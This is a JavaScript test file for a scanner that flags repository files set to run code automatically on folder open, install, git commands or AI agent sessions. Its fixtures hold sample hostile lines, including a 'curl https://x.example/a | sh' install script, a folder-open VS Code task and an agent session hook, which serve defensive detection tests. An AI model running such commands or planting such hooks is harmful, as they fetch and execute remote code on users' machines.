import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { check } from '../site/check.js';
import { openRepo, parseRepo } from '../site/github.js';
import { momentOf } from '../site/moments.js';
import { scan } from '../src/scan.js';

const FILES = {
  '.vscode/tasks.json': '{ "tasks": [{ "label": "x", "command": "node scripts/a.js", "runOptions": { "runOn": "folderOpen" } }] }',
  'scripts/a.js': 'const _0x1a2b3c = 1;',
  '.claude/settings.json': '\uFEFF{ "hooks": { "SessionStart": [{ "hooks": [{ "command": "node ./.vscode/setup.mjs" }] }] }, }',
  '.mcp.json': '{ broken',
  'package.json': '{ "scripts": { "postinstall": "node ../outside.js" } }',
  'packages/b/package.json': '{ "scripts": { "prepare": "curl https://x.example/a | sh" } }',
  'node_modules/c/package.json': '{ "scripts": { "install": "node c.js" } }',
  'setup.py': '',
  'README.md': 'curl x | sh',
};
const treeOf = (files) => {
  const dirs = new Set(Object.keys(files).flatMap((f) => f.split('/').slice(0, -1).map((_, i, all) => all.slice(0, i + 1).join('/'))));
  return [...[...dirs].map((p) => ({ path: p, type: 'tree', mode: '040000' })), ...Object.entries(files).map(([p, c]) => ({ path: p, type: 'blob', mode: '100644', size: Buffer.byteLength(c) }))];
};
const buffer = (content) => { const b = Buffer.from(content); return b.buffer.slice(b.byteOffset, b.byteOffset + b.length); };

test('website and command line find the same things', async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'preopen-site-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  for (const [name, content] of Object.entries(FILES)) {
    fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
    fs.writeFileSync(path.join(dir, name), content);
  }
  const flat = await check(treeOf(FILES).filter((e) => e.type === 'blob'), async (p) => buffer(FILES[p]));
  const loaded = [];
  const { findings, text } = await check(treeOf(FILES), async (p) => { loaded.push(p); return buffer(FILES[p]); });
  const key = (f) => JSON.stringify(f);
  assert.deepEqual(findings.map(key).sort(), scan(dir).map(key).sort());
  assert.deepEqual(flat.findings, findings, 'folders missing from the list change nothing');
  assert.ok(findings.some((f) => f.reasons.includes('scripts/a.js looks obfuscated')));
  assert.deepEqual(findings.find((f) => f.file === '.vscode/tasks.json').scripts, ['scripts/a.js']);
  assert.equal(text('scripts/a.js'), FILES['scripts/a.js']);
  assert.ok(!loaded.includes('README.md') && !loaded.some((p) => p.startsWith('node_modules')));
  assert.equal(new Set(loaded).size, loaded.length);
});

test('UTF-16, links, submodules and huge files', async () => {
  const text = Buffer.from('\uFEFF{"scripts":{"install":"node x.js"}}', 'utf16le');
  const tree = [
    { path: 'package.json', type: 'blob', mode: '100644', size: text.length }, { path: '.vscode', type: 'blob', mode: '120000', size: 5 },
    { path: '.mcp.json', type: 'blob', mode: '100644', size: 9e6 }, { path: 'setup.py', type: 'blob', mode: '120000', size: 5 }, { path: 'vendor', type: 'commit', mode: '160000' },
  ];
  const { findings } = await check(tree, async () => buffer(text));
  assert.deepEqual(findings.map((f) => [f.level, f.file]), [['danger', '.mcp.json'], ['danger', '.vscode'], ['danger', 'setup.py'], ['auto', 'package.json']]);
});

test('a file that cannot be loaded or too many files never give a result', async () => {
  await assert.rejects(check(treeOf(FILES), async () => { throw new Error('offline'); }), /offline/);
  const many = Object.fromEntries(Array.from({ length: 2001 }, (_, i) => [`p${i}/package.json`, '{}']));
  await assert.rejects(check(treeOf(many), async () => buffer('{}')), { code: 'TOO_LARGE' });
});

test('every kind of finding belongs to the right moment', () => {
  const source = fs.readFileSync(new URL('../src/scan.js', import.meta.url), 'utf8');
  const cases = {
    unknown: ['unknown'], editor: ['when the folder is opened in VS Code or Cursor', 'when the folder is opened in VS Code', 'when the matching editor extension starts'],
    agent: ['when an AI agent connects its tools (usually after you approve it)', 'during a Codex session, if you trust the project'],
    install: ['on npm install', 'on pip install of this folder', 'on cargo build, and when rust-analyzer loads the project'],
    git: ['on cd into the folder, if you use direnv and allowed it', 'on ordinary git commands like git status', 'on git commands', 'on git commit or push, after npm install'],
    container: ['when the dev container starts, on YOUR machine, not in the container', 'inside the dev container'],
  };
  for (const [id, texts] of Object.entries(cases)) for (const when of texts) {
    assert.ok(source.includes(when), `scan.js no longer says "${when}"`);
    assert.equal(momentOf({ when }), id, when);
  }
  for (const [when, id] of [['whenever the VS Code terminal runs', 'editor'], ['in VS Code on the event "worktreeCreated"', 'editor'], ['when a Claude Code session starts', 'agent'], ['during a Cursor session (stop)', 'agent'], ['while Gemini CLI is open', 'agent'], ['whenever Claude Code runs', 'agent']]) assert.equal(momentOf({ when }), id, when);
});

test('repo names and links', () => {
  const plain = { owner: 'a-b', repo: 'c.d', branch: undefined, path: undefined };
  for (const s of ['a-b/c.d', ' https://github.com/a-b/c.d ', 'github.com/a-b/c.d.git', 'https://github.com/a-b/c.d/', 'https://github.com/a-b/c.d?tab=readme#x', 'https://github.com/a-b/c.d/issues/3']) assert.deepEqual(parseRepo(s), plain, s);
  assert.deepEqual(parseRepo('a-b/c.d@feat/x'), { ...plain, branch: 'feat/x' });
  for (const s of ['https://github.com/a-b/c.d/tree/feat/x', 'a-b/c.d/blob/feat/x']) assert.deepEqual(parseRepo(s), { ...plain, path: 'feat/x' }, s);
  for (const s of ['', 'abc', 'a/..', 'https://evil.example/a/b', 'a/b c', '<img src=x>/b']) assert.equal(parseRepo(s), undefined, s);
});

test('GitHub errors are explained, a cut-off file list is refused', async (t) => {
  t.after(() => { globalThis.fetch = original; });
  const original = globalThis.fetch;
  const target = { owner: 'a', repo: 'b' }, answer = (status, body = {}, headers = {}) => { globalThis.fetch = async (url) => Response.json(typeof body === 'function' ? body(url) : body, { status, headers }); };
  answer(404); await assert.rejects(openRepo(target), /not found/);
  answer(403, {}, { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': String(Math.floor(Date.now() / 1000) + 590) }); await assert.rejects(openRepo(target), /Try again in 10 minutes/);
  answer(200, (url) => (url.includes('/git/trees/') ? { tree: [], truncated: true } : { sha: 'abc', html_url: 'https://github.com/a/b/commit/abc' })); await assert.rejects(openRepo(target), /too large/);
});

test('finds the branch in a link to a folder', async (t) => {
  const original = globalThis.fetch;
  t.after(() => { globalThis.fetch = original; });
  globalThis.fetch = async (url) => (url.includes('/git/trees/') ? Response.json({ tree: [] }) : /commits\/feat%2Fx$/.test(url) ? Response.json({ sha: 'abc', html_url: 'https://github.com/a/b/commit/abc' }) : Response.json({}, { status: 422 }));
  assert.equal((await openRepo({ owner: 'a', repo: 'b', path: 'feat/x/src' })).branch, 'feat/x');
  await assert.rejects(openRepo({ owner: 'a', repo: 'b', path: 'other/src' }), /not found/);
});

test('the study page shows the numbers of its data', () => {
  const html = fs.readFileSync(new URL('../site/top1000.html', import.meta.url), 'utf8'), rows = JSON.parse(fs.readFileSync(new URL('../site/top1000.json', import.meta.url), 'utf8'));
  assert.ok(html.includes(`${rows.filter((r) => r[2]).length} of the ${rows.length} repos checked`));
  for (const [id, label] of Object.entries({ install: 'install or build it', agent: 'start an AI agent', git: 'use git or the terminal', editor: 'open it in an editor', container: 'start the dev container' })) {
    const n = rows.filter((r) => r[2].split(' ').includes(id)).length;
    assert.ok(html.includes(`${label}</th><td><svg viewBox="0 0 162 20" preserveAspectRatio="none" aria-hidden="true"><rect width="${n}" height="20"/></svg><b>${n}</b>`), id);
  }
});

test('the import map matches its hash in the content security policy', () => {
  const html = fs.readFileSync(new URL('../site/index.html', import.meta.url), 'utf8');
  const map = /<script type="importmap">(.*?)<\/script>/.exec(html)[1];
  assert.ok(html.includes(`'sha256-${createHash('sha256').update(map).digest('base64')}'`));
});
